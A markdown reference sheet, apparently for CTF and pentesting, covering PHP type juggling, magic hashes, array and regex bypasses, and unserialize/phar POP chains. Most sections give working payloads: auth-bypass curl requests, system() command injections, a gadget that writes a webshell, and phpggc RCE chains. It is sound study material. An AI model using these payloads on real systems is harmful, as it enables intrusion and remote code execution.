---
title: PHP tricks (type juggling, magic hashes, strcmp, extract, preg, intval, unserialize)
category: web
tags: [php, type juggling, loose comparison, ==, magic hash, 0e, md5, sha1, strcmp array bypass, extract, parse_str, register_globals, intval, is_numeric, preg_match bypass, newline, preg_replace /e, unserialize, pop chain, phpggc, __wakeup, __destruct, phar, in_array, switch, json_decode, hash collision, md5 collision, include]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Type%20Juggling/README.md, https://www.php.net/manual/en/types.comparisons.php, https://github.com/ambionics/phpggc, https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html, https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/PHP.md, https://wiki.php.net/rfc/string_to_number_comparison]
---
# PHP tricks (type juggling, magic hashes, strcmp, extract, preg, intval, unserialize)

## Loose comparison (==) type juggling
**When you see:** PHP source with `==` / `!=` (not `===`), `switch` (uses loose compare), `in_array($x, $arr)` without strict flag, `array_search`.
**Try:**
```php
'abc' == 0        // true in PHP 7, FALSE in PHP 8 (saner string-number comparison)
'1e3' == '1000'   // true (both numeric strings)
'0e123' == '0e999'// true in ALL versions incl. PHP 8 (both numeric strings -> 0 == 0)
'123abc' == 123   // true in PHP 7 ; false in PHP 8
null == false == 0 == '' == []  (various combos true)
true == 'anything'                // JSON input {"password": true} beats a string compare!
in_array('1abc', [0,1,2])        // true (PHP 7)
```
```bash
# send booleans / numbers via JSON when the app json_decode()s input
curl http://target/login -H 'Content-Type: application/json' -d '{"user":"admin","pass":true}'
curl http://target/login -H 'Content-Type: application/json' -d '{"user":"admin","pass":0}'
```
**Pitfalls:** Check the PHP version (`X-Powered-By`, phpinfo, Docker tag): `'abc'==0` tricks are dead in PHP 8, but `0e` magic hashes and `true==` from JSON still work.
**Sources:** https://www.php.net/manual/en/types.comparisons.php, https://wiki.php.net/rfc/string_to_number_comparison

## Magic hashes (0e... == 0e...)
**When you see:** `if (md5($input) == $stored_hash)` where stored hash starts with `0e` followed only by digits, or `md5($a) == md5($b)` with `$a != $b`, or `md5($x) == $x`.
**Try:**
```text
MD5:    240610708 -> 0e462097431906509019562988736854     QNKCDZO -> 0e830400451993494058024219903391
        aabg7XSs, aabC9RqS, 0e215962017 (md5 of itself also 0e...: md5('0e215962017') == '0e215962017')
SHA1:   10932435112 -> 0e07766915004133176347055865026311692244   aaroZmOk, aaK1STfY, aaO8zKZF, aa3OFF9m
SHA-224: 10885164793773     SHA-256: 34250003024812, TyNOQHUS     MD4: gH0nAdHk
CRC32 / others: brute force your own with a small script (look for ^0e[0-9]+$)
```
```python
# find a custom magic value (e.g. md5(prefix+x) or sha256 with salt)
import hashlib, itertools, re
for i in itertools.count():
    h = hashlib.md5(f"SALT{i}".encode()).hexdigest()
    if re.fullmatch(r"0e\d+", h): print(i, h); break
```
**Pitfalls:** Both sides must be numeric-looking strings (`0e` + only digits). Only for `==`, not `===` or `hash_equals`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Type%20Juggling/README.md

## Arrays break hash/string functions (md5([]), strcmp([]), sha1([]))
**When you see:** `if (md5($_GET['a']) === md5($_GET['b']) && $_GET['a'] !== $_GET['b'])`, `if (strcmp($_POST['pass'], $secret) == 0)`, `strlen`, `strpos`, `preg_match` on user input.
**Try:** Send arrays: functions return NULL (PHP 7) and NULL == 0 / NULL === NULL.
```bash
curl "http://target/?a[]=1&b[]=2"                     # md5([]) === md5([]) -> NULL === NULL -> true
curl http://target/login -d "username=admin&password[]=x"   # strcmp(array, str) -> NULL ; NULL == 0 -> true
curl "http://target/?pass[]="                         # preg_match on array returns false -> may skip a check
```
**Pitfalls:** PHP 8 throws TypeError for `strcmp(array)`/`md5(array)` -> 500 error, no bypass. Then use real collisions: strict `===` on md5 needs genuine MD5 collision pairs (fastcoll / known collision files, sent URL-encoded).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Type%20Juggling/README.md

## Real MD5/SHA1 collisions for strict comparisons
**When you see:** `$a !== $b && md5($a) === md5($b)` on PHP 8 (array trick blocked), or file-hash checks.
**Try:** Use precomputed collision blocks (binary), URL-encode them.
```bash
# well-known MD5 collision pair (Marc Stevens' fastcoll output); generate your own:
./fastcoll -p prefix.txt -o a.bin b.bin
python3 -c "import urllib.parse;print(urllib.parse.quote(open('a.bin','rb').read()))"
# SHA1: SHAttered PDFs (shattered.io) give two different files with the same SHA1
```
**Pitfalls:** Data must be sent raw-binary-exact; use `--data-urlencode` or Python requests with bytes.
**Sources:** https://github.com/brimstone/fastcoll, https://shattered.io/

## extract(), parse_str(), $$var variable overwrite
**When you see:** `extract($_GET)`, `extract($_POST)`, `parse_str($_SERVER['QUERY_STRING'])` (one-arg form, PHP < 8), `foreach ($_GET as $k => $v) $$k = $v;`.
**Try:** Overwrite variables used later in checks (`$admin`, `$secret`, `$pass`, `$file`, `$flag`).
```bash
curl "http://target/?admin=1"
curl "http://target/?secret=x&input=x"            # if code compares $input to $secret after extract
curl "http://target/?_SESSION[admin]=1"            # overwrite superglobal arrays in some code paths
curl "http://target/?file=/flag.txt"
```
**Pitfalls:** `extract($x, EXTR_SKIP)` does not overwrite existing vars - target variables defined after the extract call or unset ones.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html

## intval / is_numeric / numeric string quirks
**When you see:** `if ($x < 100 && intval($x) > 1000)`, `is_numeric` checks, length limits on numbers, `$id == 0` checks.
**Try:**
```text
intval('1e3') = 1000 (PHP >= 7.1)   '1e3' < 100 is false... but '0x1A' is_numeric false in PHP 7
'1e1000' -> INF ; ' 1' and '1 ' (leading/trailing whitespace) are numeric in PHP 8
is_numeric(' 1') true ; is_numeric('1 ') true (PHP 8) ; '0.1e2' numeric
intval('12abc') = 12 ; intval([]) = 0 ; intval([1]) = 1
PHP_INT_MAX + 1 overflows to float: 9223372036854775808
Array index juggling: $arr['1'] === $arr[1]
```
**Pitfalls:** `strlen($x) < 4 && $x > 9999` -> use `1e9` (3 chars, numeric 1000000000).
**Sources:** https://www.php.net/manual/en/language.types.numeric-strings.php

## preg_match bypasses (newline, arrays, backtrack limit)
**When you see:** `if (preg_match('/^[a-z]+$/', $x))` validation, or `if (preg_match('/flag|system/i', $x)) die();` blacklists.
**Try:**
```text
Without the D modifier, $ also matches just before a final trailing newline:
  /^[a-z]+$/  accepts "abc\n" (trailing newline)  -> payload: abc%0a  (useful when the value is later used in a shell or filename)
  /^...$/m    accepts "safe\nEVIL" -> payload: safe%0aEVIL
Array input: preg_match('/x/', array) returns false (warning) -> skips a "die if match" check
Backtrack limit: string of 1,000,000+ chars makes preg_match return false (pcre.backtrack_limit) -> bypass "if(preg_match(...)) die"
```
```python
import requests
requests.post("http://target/", data={"code": "<?php system('id'); //" + "a"*1000001})
```
**Pitfalls:** `preg_match` returns `false` (error), not 0 - code using `if (!preg_match(...))` treats it like no match only when compared loosely.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html

## preg_replace /e, create_function, assert, call_user_func
**When you see:** Old PHP (< 7): `preg_replace('/(.*)/e', $replacement, $input)`; `assert("strpos('$page', '..') === false")`; `create_function`; `call_user_func($_GET['f'], $_GET['a'])`; `$_GET['f']($_GET['a'])`.
**Try:**
```text
preg_replace /e:  ?pattern=/x/e&replace=system('id')&subject=x   or  ${system(id)} inside the matched text
assert (PHP < 7.2 string assert):  ?page=' and die(system('cat /flag')) or '
call_user_func:   ?f=system&a=id     ?f=file_get_contents&a=/flag.txt     ?f=highlight_file&a=index.php
dynamic call:     ?f=passthru&a=ls   ;   'sys'.'tem'  via  ("sys"."tem")("id")
```
**Pitfalls:** `assert` string evaluation was removed in PHP 8. Use `highlight_file`/`show_source` to read source when `system` is disabled.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html

## unserialize() and POP chains (PHP object injection)
**When you see:** `unserialize($_COOKIE['user'])`, base64 cookie decoding to `O:4:"User":2:{...}`, classes with `__wakeup`, `__destruct`, `__toString`, `__call`, `__get`. Laravel/Symfony/Monolog/Guzzle in composer.json.
**Try:** Edit serialized properties, or build a POP chain from classes in the source; use phpggc for framework gadgets.
```php
<?php
class User { public $username = "admin"; public $isAdmin = true; }
echo base64_encode(serialize(new User));     // O:4:"User":2:{s:8:"username";s:5:"admin";s:7:"isAdmin";b:1;}
// gadget example: class Logger { public $file; public $data; function __destruct(){ file_put_contents($this->file,$this->data);} }
class Logger { public $file='/var/www/html/s.php'; public $data='<?php system($_GET[0]);?>'; }
echo urlencode(serialize(new Logger));
```
```bash
git clone https://github.com/ambionics/phpggc
./phpggc -l                                 # list chains
./phpggc Laravel/RCE9 system id -b          # base64 output
./phpggc Monolog/RCE1 system 'cat /flag.txt' -u   # url-encoded
./phpggc -p phar -o evil.phar Monolog/RCE1 system id   # phar polyglot for phar:// triggers
```
**Pitfalls:** Private/protected properties serialize with null bytes (`\0User\0name`, `\0*\0name`) - use `urlencode`/base64 and never copy-paste them as text. `s:N:` lengths must match exactly. `__wakeup` bypass (CVE-2016-7124, PHP < 7.0.10): declare more properties than exist (`O:4:"User":3:{...}` with 2 props). `+` before numbers (`O:+4:`) bypasses regexes like `/O:\d+:/`.
**Sources:** https://github.com/ambionics/phpggc, https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/PHP.md

## Phar deserialization via file functions
**When you see:** File upload (images allowed) + a file operation on a user-supplied path: `file_exists`, `is_file`, `filesize`, `getimagesize`, `md5_file`, `fopen` (PHP < 8.0 triggers metadata unserialize).
**Try:** Upload a phar polyglot disguised as JPG/GIF and access it with `phar://`.
```bash
./phpggc -pj real.jpg -o evil.jpg Monolog/RCE1 system id     # JPEG/phar polyglot
curl "http://target/check.php?file=phar://uploads/evil.jpg/test"
```
**Pitfalls:** PHP 8 no longer auto-unserializes phar metadata on stream access; check version.
**Sources:** https://github.com/ambionics/phpggc

## Misc PHP gotchas: include tricks, $_SERVER, short tags, highlight
**When you see:** Assorted PHP challenge snippets.
**Try:**
```text
$_SERVER['PHP_SELF'] / REQUEST_URI reflect your path -> /index.php/"><script>alert(1)</script>
basename() drops non-ASCII leading bytes: /index.php/config.php/%ff?source  (CVE-style trick in some CTFs)
Query string with '.' or ' ' in parameter names converts to '_' : ?a.b=1 -> $_GET['a_b']; use a[b=1 -> $_GET['a_b'] too
str_replace('../','',$x) is single-pass: ....// -> ../
file_get_contents('data:,hello') returns "hello" when a check wants specific file content (also php://input)
?source / ?debug / ?view-source parameters often print highlight_file(__FILE__)
<?= is always enabled; <? needs short_open_tag
```
**Pitfalls:** PHP converts `.`, space, `[` in parameter names to `_` - matters when the WAF checks `a_b` but you can send `a.b`.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html
